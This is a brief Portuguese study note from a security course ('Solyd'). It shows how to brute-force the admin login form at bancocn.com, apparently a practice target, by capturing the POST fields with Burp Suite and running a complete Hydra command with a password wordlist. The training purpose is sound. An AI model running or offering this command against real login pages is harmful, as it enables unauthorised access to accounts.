---
tags: [curso, criptografia, solyd, bruteforce, hydra]
tipo: curso
fonte: "Solyd"
---

# Bruteforce em Forms

## Formulário de login do bancocn

Descobrimos que `bancocn.com/admin` tem um formulário de login.

Usando o Burp Suite para interceptar a requisição POST, descobrimos que os campos são `user` e `password`.

![[Pasted image 20261214145703.png]]

Então é só deixar o Hydra trabalhar:

```bash
hydra www.bancocn.com -l admin -P passwords.txt http-post-form "/admin/index.php:user=^USER^&password=^PASS^:S=home" -V
```

![[Pasted image 20261214151130.png]]

## Links relacionados

- [[BruteForce]]
- [[Cursos/Solyd/Criptografia/_index|Índice de Criptografia]]
